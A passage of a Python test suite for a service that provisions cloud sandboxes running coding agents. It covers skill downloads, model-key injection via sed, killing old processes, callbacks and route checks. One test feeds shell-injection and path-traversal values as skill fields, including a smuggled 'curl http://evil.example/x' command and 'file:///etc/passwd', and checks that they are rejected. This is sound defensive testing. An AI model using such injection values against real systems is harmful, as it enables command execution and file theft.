# coding=utf-8
"""云端数字员工预置路由与预置流程测试。

覆盖：
- CloudAgentSandbox.provision 的五步串行顺序（创建沙箱 → 清空 skills 目录后
  重新下载 → 注入模型配置（api_key/base_url）→ 终结旧 agent 进程树 → 后台启动
  对应 cli 的 code agent）
- 旧 agent 进程树终结与"无旧进程跳过"分支
- 预置完成后回调 WebApiClient.workers.skill_digital_worker_create_callback
  （成功带 agent_url，失败带 reason）
- 路由参数校验（digital_worker_id 为空返回 400）
- 路由接受合法请求返回 202，并以正确参数触发预置流程
- in-flight 去重：同一 digital_worker_id 预置进行中重复请求返回 409，任务完成后恢复
"""

from __future__ import annotations

import asyncio
import os
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock, patch

import httpx
import pytest
from fastapi import FastAPI

# 沙箱配置在模块导入期校验服务地址，测试不发起真实网络请求。
os.environ.setdefault("SANDBOX_SERVER", "http://sandbox.test")
os.environ.setdefault("SANDBOX_SELF_SERVER", "http://sandbox.test")
os.environ.setdefault("SANDBOX_SELF_K8S_HOST", "https://k8s.test")
# 模型网关环境变量：provision 在 skill 下载后会注入模型配置（读这两个变量），
# 测试里固定给出假值，保证预置流程的命令序列确定（注入步骤必定执行一次）。
os.environ.setdefault("OPENAI_API_KEY", "test-api-key")
os.environ.setdefault("OPENAI_BASE_URL", "https://models.example.com/v1")

from api.cloud_digital_worker_router import (  # noqa: E402
    CLOUD_DIGITAL_WORKER_PATH,
    get_cloud_digital_worker_router,
)
from sandbox.cloud_agent_sandbox import CloudAgentSandbox  # noqa: E402
from webapi.models import SkillsResponse  # noqa: E402


_SKILL = {
    "skill_id": "s-1",
    "skill_name": "demo-skill",
    "url": "http://files.example.com/demo-skill.zip",
    "version": "1.0.0",
}

# create_or_connect 挂存储返回里 pvc 索引名（挂/不挂存储都由 user_id 推导）。
_PVC = "user-dw-1-workspace-s3"


def _mock_kill_no_old() -> SimpleNamespace:
    """``_kill_previous_agent``"无旧进程"分支的 commands.run 返回。"""
    return SimpleNamespace(id="kill-none", exit_code=0, text="__NO_OLD_AGENT__", error=None)


# 伪沙箱 7777 端口 endpoint（获取方式与 test_create_sandbox_no_storage 一致）。
_EP_ENDPOINT = "http://sb-ep:7777"
# 默认 cli 为 claudecode：agent_url = endpoint + "/agents/claude-code-agent"
_AGENT_URL = f"{_EP_ENDPOINT}/agents/claude-code-agent"


def _make_web_mock() -> MagicMock:
    """构造 WebApiClient mock，回调方法为 AsyncMock 以便断言调用参数。"""
    web_client = MagicMock()
    web_client.workers.skill_digital_worker_create_callback = AsyncMock()
    return web_client


# ---------------------------------------------------------------------------
# CloudAgentSandbox.provision 流程
# ---------------------------------------------------------------------------


class TestProvision:
    @pytest.mark.asyncio
    async def test_provision_sequential_steps(self) -> None:
        """provision 依次执行：创建挂存储沙箱 → 清空并重新下载 skills → 终结旧 agent → 启动新 agent。"""
        # 模拟 SandboxClient：create_or_connect 返回沙箱信息，get_sandbox 返回
        # 可执行命令的伪沙箱。
        fake_sandbox = MagicMock()
        # 五次命令调用：清空 skills 目录 → 下载 skill → 注入模型配置（api_key/base_url） → 终结旧 agent（无旧进程）→ 后台启动 agent。
        fake_sandbox.commands.run = AsyncMock(
            side_effect=[
                SimpleNamespace(id="wipe", exit_code=0),
                SimpleNamespace(id="dl-1", exit_code=0),
                SimpleNamespace(id="inject", exit_code=0),
                _mock_kill_no_old(),
                SimpleNamespace(id="bg-1", exit_code=None),
            ]
        )
        # 沙箱 7777 端口 endpoint（与 test_create_sandbox_no_storage 获取方式一致）。
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint=_EP_ENDPOINT)
        )
        # WebApiClient mock：断言预置完成后的创建结果回调。
        web_client = _make_web_mock()
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            return_value={
                "sandbox_id": "sb-1",
                "user_id": "dw-1",
                "reused": False,
                "pvc": _PVC,
            }
        )
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")

            result = await wrapper.provision(
                "dw-1",
                skills=[SkillsResponse.model_validate(_SKILL)],
            )

        # 1. 创建/复用沙箱：user_id 用数字员工 id，挂载存储（mount_storage=True）
        client.create_or_connect.assert_awaited_once_with(
            user_id="dw-1",
            image=CloudAgentSandbox.DEFAULT_IMAGE,
            mount_storage=True,
        )
        # 2. 连接沙箱
        client.get_sandbox.assert_awaited_once_with("sb-1")

        # 3. 命令调用顺序：清空 skills 目录 → 下载 skill → 注入模型配置 → 终结旧 agent → 后台启动 agent
        assert fake_sandbox.commands.run.await_count == 5
        wipe_call, download_call, inject_call, kill_call, agent_call = fake_sandbox.commands.run.await_args_list
        # 先清空 skills 目录再下载：rm -rf 整个目录 + mkdir -p 重建
        assert "rm -rf" in wipe_call.args[0]
        assert CloudAgentSandbox.SKILLS_TARGET_PATH in wipe_call.args[0]
        assert "mkdir -p" in wipe_call.args[0]
        # 下载命令覆盖式：先落 .tmp 临时目录，成功后再原子替换旧目录
        assert "curl" in download_call.args[0]
        assert _SKILL["url"] in download_call.args[0]
        assert f"{CloudAgentSandbox.SKILLS_TARGET_PATH}/demo-skill" in download_call.args[0]
        assert ".tmp" in download_call.args[0]
        assert "mv " in download_call.args[0]
        # 注入命令在下载与终结之间执行：sed 替换 $(OPENAI_API_KEY)/$(OPENAI_BASE_URL)
        # 占位符，覆盖两个配置文件
        assert "sed -i" in inject_call.args[0]
        assert r"\$(OPENAI_API_KEY)" in inject_call.args[0]
        assert r"\$(OPENAI_BASE_URL)" in inject_call.args[0]
        # base_url 归一化为 Anthropic 根地址：去掉 /v1
        assert "test-api-key" in inject_call.args[0]
        assert r"s|\$(OPENAI_BASE_URL)|https://models.example.com|g" in inject_call.args[0]
        for path in CloudAgentSandbox.CLI_CONFIG_FILES:
            assert path in inject_call.args[0]
        # 终结命令在下载与启动之间执行
        assert "pgrep" in kill_call.args[0]
        assert "claude_agen[t].py" in kill_call.args[0]
        # 后台启动命令必须带 background=True（默认 cli 为 claudecode）
        assert agent_call.args[0] == CloudAgentSandbox.CLAUDE_CODE_AGENT_CMD
        assert agent_call.kwargs["opts"].background is True

        assert result == {
            "sandbox_id": "sb-1",
            "user_id": "dw-1",
            "reused": False,
            "pvc": _PVC,
            "skills": ["demo-skill"],
            "killed_previous_pids": [],
            "agent_execution_id": "bg-1",
            "agent_url": _AGENT_URL,
        }

        # 4. 预置完成后回调 MultiAgent 后端：success + agent_url
        web_client.workers.skill_digital_worker_create_callback.assert_awaited_once_with(
            digital_worker_id="dw-1",
            status="success",
            agent_url=_AGENT_URL,
            sandbox_id="sb-1",
            reason="",
        )

    @pytest.mark.asyncio
    async def test_provision_claude_code_uses_claude_command_and_url(self) -> None:
        """cli="claudecode" 时后台启动 claude_agent.py，agent_url 指向 /agents/claude-code-agent。"""
        fake_sandbox = MagicMock()
        fake_sandbox.commands.run = AsyncMock(
            side_effect=[
                SimpleNamespace(id="wipe", exit_code=0),  # 清空 skills 目录
                SimpleNamespace(id="dl-1", exit_code=0),  # 下载 skill
                SimpleNamespace(id="inject", exit_code=0),  # 注入模型配置（api_key/base_url）
                _mock_kill_no_old(),
                SimpleNamespace(id="bg-1", exit_code=None),  # 后台启动 agent
            ]
        )
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint=_EP_ENDPOINT)
        )
        web_client = _make_web_mock()
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            return_value={
                "sandbox_id": "sb-claude",
                "user_id": "dw-1",
                "reused": False,
                "pvc": _PVC,
            }
        )
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            result = await wrapper.provision(
                "dw-1",
                skills=[SkillsResponse.model_validate(_SKILL)],
                cli="claudecode",
            )

        # 启动命令切到 claude_agent.py，agent_url 拼 /agents/claude-code-agent
        _, _, _, _, agent_call = fake_sandbox.commands.run.await_args_list
        assert agent_call.args[0] == CloudAgentSandbox.CLAUDE_CODE_AGENT_CMD
        assert agent_call.kwargs["opts"].background is True
        expected_url = f"{_EP_ENDPOINT}/agents/claude-code-agent"
        assert result["agent_url"] == expected_url
        # 回调与结果 agent_url 保持一致
        web_client.workers.skill_digital_worker_create_callback.assert_awaited_once_with(
            digital_worker_id="dw-1",
            status="success",
            agent_url=expected_url,
            sandbox_id="sb-claude",
            reason="",
        )

    @pytest.mark.asyncio
    async def test_provision_unknown_cli_falls_back_to_default(self) -> None:
        """未知 cli 值回落默认 claudecode：claude 命令 + /agents/claude-code-agent。"""
        fake_sandbox = MagicMock()
        fake_sandbox.commands.run = AsyncMock(
            side_effect=[
                SimpleNamespace(id="wipe", exit_code=0),
                SimpleNamespace(id="dl-1", exit_code=0),
                SimpleNamespace(id="inject", exit_code=0),
                _mock_kill_no_old(),
                SimpleNamespace(id="bg-1", exit_code=None),
            ]
        )
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint=_EP_ENDPOINT)
        )
        web_client = _make_web_mock()
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            return_value={
                "sandbox_id": "sb-fallback",
                "user_id": "dw-1",
                "reused": False,
                "pvc": _PVC,
            }
        )
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            result = await wrapper.provision(
                "dw-1",
                skills=[SkillsResponse.model_validate(_SKILL)],
                cli="unknown-cli",
            )

        _, _, _, _, agent_call = fake_sandbox.commands.run.await_args_list
        assert agent_call.args[0] == CloudAgentSandbox.CLAUDE_CODE_AGENT_CMD
        assert result["agent_url"] == f"{_EP_ENDPOINT}/agents/claude-code-agent"

    @pytest.mark.asyncio
    async def test_provision_schemeless_endpoint_prefixed_with_https(self) -> None:
        """沙箱 endpoint 不带 scheme 时，agent_url 补 https:// 前缀再回调。"""
        fake_sandbox = MagicMock()
        fake_sandbox.commands.run = AsyncMock(
            side_effect=[
                SimpleNamespace(id="wipe", exit_code=0),  # 清空 skills 目录
                SimpleNamespace(id="dl-1", exit_code=0),  # 下载 skill
                SimpleNamespace(id="inject", exit_code=0),  # 注入模型配置（api_key/base_url）
                _mock_kill_no_old(),
                SimpleNamespace(id="bg-1", exit_code=None),
            ]
        )
        # 沙箱 7777 endpoint 不带 scheme（如 "sb-ep:7777"），agent_url 需补 https://
        # （opensandbox 域名走 https 访问）
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint="sb-ep:7777")
        )
        web_client = _make_web_mock()
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            return_value={
                "sandbox_id": "sb-1",
                "user_id": "dw-1",
                "reused": False,
                "pvc": _PVC,
            }
        )
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            result = await wrapper.provision(
                "dw-1",
                skills=[SkillsResponse.model_validate(_SKILL)],
            )

        # 补上 https:// 前缀，回调与结果保持一致
        expected_url = "https://sb-ep:7777/agents/claude-code-agent"
        assert result["agent_url"] == expected_url
        web_client.workers.skill_digital_worker_create_callback.assert_awaited_once_with(
            digital_worker_id="dw-1",
            status="success",
            agent_url=expected_url,
            sandbox_id="sb-1",
            reason="",
        )

    @pytest.mark.asyncio
    async def test_provision_skill_download_failure_isolated(self) -> None:
        """单个 skill 下载失败只记告警跳过，不影响后续 skill 与 agent 启动。"""
        fake_sandbox = MagicMock()
        fake_sandbox.commands.run = AsyncMock(
            side_effect=[
                SimpleNamespace(id="wipe", exit_code=0),  # 清空 skills 目录
                SimpleNamespace(id="dl-bad", exit_code=1),  # 坏 skill 下载失败
                SimpleNamespace(id="dl-ok", exit_code=0),  # 正常 skill
                SimpleNamespace(id="inject", exit_code=0),  # 注入模型配置（api_key/base_url）
                _mock_kill_no_old(),  # 终结旧 agent（无旧进程）
                SimpleNamespace(id="bg-1", exit_code=None),  # 后台启动 agent
            ]
        )
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint=_EP_ENDPOINT)
        )
        web_client = _make_web_mock()
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            return_value={
                "sandbox_id": "sb-2",
                "user_id": "dw-1",
                "reused": True,
                "pvc": _PVC,
            }
        )
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            result = await wrapper.provision(
                "dw-1",
                skills=[
                    SkillsResponse.model_validate(_SKILL),
                    SkillsResponse.model_validate(
                        {**_SKILL, "skill_id": "s-2", "skill_name": "ok-skill"}
                    ),
                ],
            )

        # 只有成功落盘的 skill 名进结果，agent 仍照常启动
        assert result["skills"] == ["ok-skill"]
        assert result["agent_execution_id"] == "bg-1"
        assert result["killed_previous_pids"] == []
        # 预置整体成功仍回调 success
        web_client.workers.skill_digital_worker_create_callback.assert_awaited_once_with(
            digital_worker_id="dw-1",
            status="success",
            agent_url=_AGENT_URL,
            sandbox_id="sb-2",
            reason="",
        )

    @pytest.mark.asyncio
    async def test_provision_dict_skill_and_invalid_skipped(self) -> None:
        """dict 形式 skill 兼容；缺 skill_name/url 或非法 dict 被跳过。"""
        fake_sandbox = MagicMock()
        fake_sandbox.commands.run = AsyncMock(
            side_effect=[
                SimpleNamespace(id="wipe", exit_code=0),  # 清空 skills 目录
                SimpleNamespace(id="dl-1", exit_code=0),  # 唯一有效 skill
                SimpleNamespace(id="inject", exit_code=0),  # 注入模型配置（api_key/base_url）
                _mock_kill_no_old(),
                SimpleNamespace(id="bg-1", exit_code=None),
            ]
        )
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint=_EP_ENDPOINT)
        )
        web_client = _make_web_mock()
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            return_value={
                "sandbox_id": "sb-3",
                "user_id": "dw-1",
                "reused": False,
                "pvc": _PVC,
            }
        )
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            result = await wrapper.provision(
                "dw-1",
                skills=[
                    _SKILL,  # dict 形式
                    {"bad": "data"},  # 非法 dict，跳过
                    {"skill_name": "", "url": "", "skill_id": "s-x", "version": "1"},  # 空字段，跳过
                ],
            )

        assert result["skills"] == ["demo-skill"]
        # 命令调用：清空 + 下载一次 + 注入模型配置（api_key/base_url） + 终结旧 agent + 启动 agent（两个坏 skill 不产生下载命令）
        assert fake_sandbox.commands.run.await_count == 5
        web_client.workers.skill_digital_worker_create_callback.assert_awaited_once()

    @pytest.mark.asyncio
    async def test_provision_skips_injection_skill_name_and_url(self) -> None:
        """含 shell 元字符/目录穿越的 skill_name 与非法 url 被跳过，不拼入命令。"""
        fake_sandbox = MagicMock()
        fake_sandbox.commands.run = AsyncMock(
            side_effect=[
                SimpleNamespace(id="wipe", exit_code=0),  # 清空 skills 目录
                SimpleNamespace(id="dl-ok", exit_code=0),  # 唯一合法 skill
                SimpleNamespace(id="inject", exit_code=0),  # 注入模型配置（api_key/base_url）
                _mock_kill_no_old(),
                SimpleNamespace(id="bg-1", exit_code=None),  # 后台启动 agent
            ]
        )
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint=_EP_ENDPOINT)
        )
        web_client = _make_web_mock()
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            return_value={
                "sandbox_id": "sb-4",
                "user_id": "dw-1",
                "reused": False,
                "pvc": _PVC,
            }
        )
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            result = await wrapper.provision(
                "dw-1",
                skills=[
                    # skill_name 携带引号/分号命令逃逸
                    SkillsResponse.model_validate(
                        {**_SKILL, "skill_id": "s-bad-1", "skill_name": 'evil"; echo pwned; echo "'}
                    ),
                    # skill_name 目录穿越
                    SkillsResponse.model_validate(
                        {**_SKILL, "skill_id": "s-bad-2", "skill_name": "../../escape"}
                    ),
                    # url 携带引号逃逸
                    SkillsResponse.model_validate(
                        {**_SKILL, "skill_id": "s-bad-3", "url": '"; curl http://evil.example/x; echo "'}
                    ),
                    # url scheme 非法（file:// 指向本地资源）
                    SkillsResponse.model_validate(
                        {**_SKILL, "skill_id": "s-bad-4", "url": "file:///etc/passwd"}
                    ),
                    # 合法 skill 正常下载
                    SkillsResponse.model_validate(
                        {**_SKILL, "skill_id": "s-ok", "skill_name": "safe-skill"}
                    ),
                ],
            )

        # 仅合法 skill 落盘；恶意项全部跳过，下载命令只执行一次
        assert result["skills"] == ["safe-skill"]
        # 命令调用：清空 + 下载一次 + 注入模型配置（api_key/base_url） + 终结旧 agent + 启动 agent
        assert fake_sandbox.commands.run.await_count == 5
        _, download_call, _, _, _ = fake_sandbox.commands.run.await_args_list
        assert "evil" not in download_call.args[0]
        assert "escape" not in download_call.args[0]
        assert "file:///etc/passwd" not in download_call.args[0]
        # url 经 sh_quote 单引号转义后拼入命令
        assert f"'{_SKILL['url']}'" in download_call.args[0]
        # 预置整体成功仍回调 success
        web_client.workers.skill_digital_worker_create_callback.assert_awaited_once()

    @pytest.mark.asyncio
    async def test_provision_kills_previous_agent_process_tree(self) -> None:
        """存在旧 agent 进程时，provision 终结其进程树后再启动新 agent。"""
        fake_sandbox = MagicMock()
        fake_sandbox.commands.run = AsyncMock(
            side_effect=[
                SimpleNamespace(id="wipe", exit_code=0),  # 清空 skills 目录
                SimpleNamespace(id="dl-1", exit_code=0),
                SimpleNamespace(id="inject", exit_code=0),  # 注入模型配置（api_key/base_url）
                # 终结命令输出空格分隔的 pid 列表
                SimpleNamespace(id="kill-1", exit_code=0, text="101 102 103", error=None),
                SimpleNamespace(id="bg-1", exit_code=None),
            ]
        )
        fake_sandbox.get_endpoint = AsyncMock(
            return_value=SimpleNamespace(endpoint=_EP_ENDPOINT)
        )
        web_client = _make_web_mock()
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            return_value={
                "sandbox_id": "sb-k",
                "user_id": "dw-1",
                "reused": True,
                "pvc": _PVC,
            }
        )
        client.get_sandbox = AsyncMock(return_value=fake_sandbox)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            result = await wrapper.provision(
                "dw-1",
                skills=[SkillsResponse.model_validate(_SKILL)],
            )

        # 旧 agent 进程树 pid 被记录；新 agent 照常后台启动
        assert result["killed_previous_pids"] == ["101", "102", "103"]
        assert result["agent_execution_id"] == "bg-1"
        assert result["agent_url"] == _AGENT_URL
        # 终结命令在下载与启动之间执行，且用反自匹配模式避免误杀自身
        _, _, _, kill_call, agent_call = fake_sandbox.commands.run.await_args_list
        assert "pgrep" in kill_call.args[0]
        assert "claude_agen[t].py" in kill_call.args[0]
        assert agent_call.args[0] == CloudAgentSandbox.CLAUDE_CODE_AGENT_CMD
        assert agent_call.kwargs["opts"].background is True
        # 预置完成后回调成功
        web_client.workers.skill_digital_worker_create_callback.assert_awaited_once_with(
            digital_worker_id="dw-1",
            status="success",
            agent_url=_AGENT_URL,
            sandbox_id="sb-k",
            reason="",
        )

    @pytest.mark.asyncio
    async def test_provision_failure_notifies_failed_callback(self) -> None:
        """预置任一步失败时回调 failed（带 reason），并向上抛出原异常。"""
        # create_or_connect 直接抛错：失败发生在建沙箱前，sandbox_id 为空。
        client = MagicMock()
        client.create_or_connect = AsyncMock(
            side_effect=RuntimeError("k8s 不可达")
        )
        web_client = _make_web_mock()

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient", return_value=client),
            patch(
                "sandbox.cloud_agent_sandbox.get_sandbox_config",
                return_value=SimpleNamespace(),
            ),
            patch(
                "webapi.provider.get_default_webapi_client",
                return_value=web_client,
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            with pytest.raises(RuntimeError, match="k8s 不可达"):
                await wrapper.provision(
                    "dw-1",
                    skills=[SkillsResponse.model_validate(_SKILL)],
                )

        # 失败仍回调 failed，reason 携带异常信息，sandbox_id 为空
        web_client.workers.skill_digital_worker_create_callback.assert_awaited_once_with(
            digital_worker_id="dw-1",
            status="failed",
            agent_url="",
            sandbox_id="",
            reason="k8s 不可达",
        )


class TestInjectModelConfig:
    """``CloudAgentSandbox._inject_model_config`` 模型网关 api_key/base_url 注入。"""

    @pytest.mark.parametrize(
        ("raw", "expected"),
        [
            # 宿主按 OpenAI 兼容约定带 /v1：去掉尾段得 Anthropic 根地址
            (
                "https://gw.example.com/v1",
                "https://gw.example.com",
            ),
            # 不带 /v1 时保持原样
            (
                "https://gw.example.com",
                "https://gw.example.com",
            ),
            # 尾斜杠与首尾空白一并归一化
            (
                " https://gw.example.com/v1/ ",
                "https://gw.example.com",
            ),
            # 网关带路径前缀：只去尾段 /v1，保留前缀
            (
                "https://gw.example.com/openai/v1",
                "https://gw.example.com/openai",
            ),
            ("", ""),
        ],
    )
    def test_normalize_base_url(self, raw: str, expected: str) -> None:
        """宿主地址带不带 /v1 都归一化为 Anthropic 根地址。"""
        assert CloudAgentSandbox._normalize_base_url(raw) == expected

    @pytest.mark.asyncio
    async def test_injects_api_key_and_base_url_into_config_files(self) -> None:
        """环境变量齐全时替换两类占位符，base_url 归一化后写入配置文件。

        Anthropic 配置取不带 /v1 的根地址；宿主 OPENAI_BASE_URL 本身的 /v1
        尾段在替换时归一化。
        """
        fake_sandbox = MagicMock()
        fake_sandbox.id = "sb-model"
        fake_sandbox.commands.run = AsyncMock(
            return_value=SimpleNamespace(id="inject", exit_code=0)
        )
        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient"),
            patch("sandbox.cloud_agent_sandbox.get_sandbox_config"),
            patch.dict(
                os.environ,
                {
                    "OPENAI_API_KEY": "key_1",
                    "OPENAI_BASE_URL": "https://gw.example.com/v1",
                },
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            await wrapper._inject_model_config(fake_sandbox)

        assert fake_sandbox.commands.run.await_count == 1
        script = fake_sandbox.commands.run.await_args.args[0]
        # sed pattern 匹配占位符（\$ 在 BRE 里转义为字面量 $）
        assert r"\$(OPENAI_API_KEY)" in script
        assert r"\$(OPENAI_BASE_URL)" in script
        assert "key_1" in script
        # base_url 归一化为 Anthropic 根地址（不带 /v1）
        assert r"s|\$(OPENAI_BASE_URL)|https://gw.example.com|g" in script
        for path in CloudAgentSandbox.CLI_CONFIG_FILES:
            assert path in script
        assert "sed -i" in script

    @pytest.mark.asyncio
    async def test_skips_when_env_missing(self) -> None:
        """OPENAI_API_KEY/OPENAI_BASE_URL 都缺失时跳过，不执行任何命令。"""
        fake_sandbox = MagicMock()
        fake_sandbox.id = "sb-model"
        fake_sandbox.commands.run = AsyncMock()
        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient"),
            patch("sandbox.cloud_agent_sandbox.get_sandbox_config"),
            patch.dict(
                os.environ,
                {"OPENAI_API_KEY": "", "OPENAI_BASE_URL": ""},
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            await wrapper._inject_model_config(fake_sandbox)

        fake_sandbox.commands.run.assert_not_awaited()

    @pytest.mark.asyncio
    async def test_only_api_key_injected_when_base_url_missing(self) -> None:
        """只配置 api_key 时仅替换 api_key 占位符，不把空地址写进配置（fail-open）。"""
        fake_sandbox = MagicMock()
        fake_sandbox.id = "sb-model"
        fake_sandbox.commands.run = AsyncMock(
            return_value=SimpleNamespace(id="inject", exit_code=0)
        )
        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient"),
            patch("sandbox.cloud_agent_sandbox.get_sandbox_config"),
            patch.dict(
                os.environ,
                {"OPENAI_API_KEY": "key_1", "OPENAI_BASE_URL": ""},
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            await wrapper._inject_model_config(fake_sandbox)

        script = fake_sandbox.commands.run.await_args.args[0]
        assert r"\$(OPENAI_API_KEY)" in script
        assert "key_1" in script
        assert r"\$(OPENAI_BASE_URL)" not in script

    @pytest.mark.asyncio
    async def test_escapes_special_chars_in_replacement(self) -> None:
        """替换值含 sed 特殊字符（\\ & | 与单引号）时，sed 程序整体被转义并用单引号包裹。"""
        fake_sandbox = MagicMock()
        fake_sandbox.id = "sb-model"
        fake_sandbox.commands.run = AsyncMock(
            return_value=SimpleNamespace(id="inject", exit_code=0)
        )
        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient"),
            patch("sandbox.cloud_agent_sandbox.get_sandbox_config"),
            patch.dict(
                os.environ,
                {
                    "OPENAI_API_KEY": "k\\e'y",
                    "OPENAI_BASE_URL": "https://gw.example.com/a&b|c/v1",
                },
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            await wrapper._inject_model_config(fake_sandbox)

        script = fake_sandbox.commands.run.await_args.args[0]
        # pattern 里 \$ 是字面量 $（匹配 $(OPENAI_BASE_URL)）
        assert r"\$(OPENAI_BASE_URL)" in script
        # 替换值里的 \ & | 已转义，而不是原样拼入（| 是本 sed 的分隔符）
        assert "https://gw.example.com/a\\&b\\|c" in script
        assert "k\\\\e" in script
        # 值里的单引号经 sh_quote 拆成 '"'"' 段，不会提前闭合 sed 参数的单引号
        assert '''e'"'"'y''' in script

    @pytest.mark.asyncio
    async def test_sed_failure_only_warns(self) -> None:
        """sed 替换失败（exit_code 非 0）只记告警，不抛异常。"""
        fake_sandbox = MagicMock()
        fake_sandbox.id = "sb-model"
        fake_sandbox.commands.run = AsyncMock(
            return_value=SimpleNamespace(id="inject", exit_code=1)
        )
        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient"),
            patch("sandbox.cloud_agent_sandbox.get_sandbox_config"),
            patch.dict(
                os.environ,
                {
                    "OPENAI_API_KEY": "key_1",
                    "OPENAI_BASE_URL": "https://gw.example.com/v1",
                },
            ),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            await wrapper._inject_model_config(fake_sandbox)

        fake_sandbox.commands.run.assert_awaited_once()


class TestWaitEndpoint:
    """``CloudAgentSandbox._wait_endpoint`` 端口轮询行为。

    agent 后台启动后需数秒才绑定 7777 端口，期间 get_endpoint 会抛异常；
    轮询应持续重试直到成功，或在上限时间后抛 TimeoutError。
    """

    @pytest.mark.asyncio
    async def test_retries_until_endpoint_available(self) -> None:
        """get_endpoint 前两次抛异常、第三次成功：轮询重试并返回 endpoint。"""
        fake_sandbox = MagicMock()
        fake_sandbox.id = "sb-x"
        attempts = {"n": 0}

        async def flaky_get_endpoint(port):
            attempts["n"] += 1
            if attempts["n"] < 3:
                raise RuntimeError("端口未就绪")
            return SimpleNamespace(endpoint=_EP_ENDPOINT)

        fake_sandbox.get_endpoint = AsyncMock(side_effect=flaky_get_endpoint)

        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient"),
            patch("sandbox.cloud_agent_sandbox.get_sandbox_config"),
        ):
            wrapper = CloudAgentSandbox(profile="self")
            endpoint = await wrapper._wait_endpoint(fake_sandbox, 7777)

        assert endpoint.endpoint == _EP_ENDPOINT
        # 前两次失败 + 第三次成功 = 共 3 次调用
        assert fake_sandbox.get_endpoint.await_count == 3

    @pytest.mark.asyncio
    async def test_times_out_when_port_never_available(self) -> None:
        """端口始终不可用时，轮询超时后抛 TimeoutError。"""
        fake_sandbox = MagicMock()
        fake_sandbox.id = "sb-x"
        fake_sandbox.get_endpoint = AsyncMock(
            side_effect=RuntimeError("端口未就绪")
        )

        # 缩短轮询参数避免测试等满 30s；0.3s / 0.05s 仍会轮询多次。
        with (
            patch("sandbox.cloud_agent_sandbox.SandboxClient"),
            patch("sandbox.cloud_agent_sandbox.get_sandbox_config"),
            patch.object(CloudAgentSandbox, "ENDPOINT_POLL_TIMEOUT_S", 0.3),
            patch.object(CloudAgentSandbox, "ENDPOINT_POLL_INTERVAL_S", 0.05),
        ):
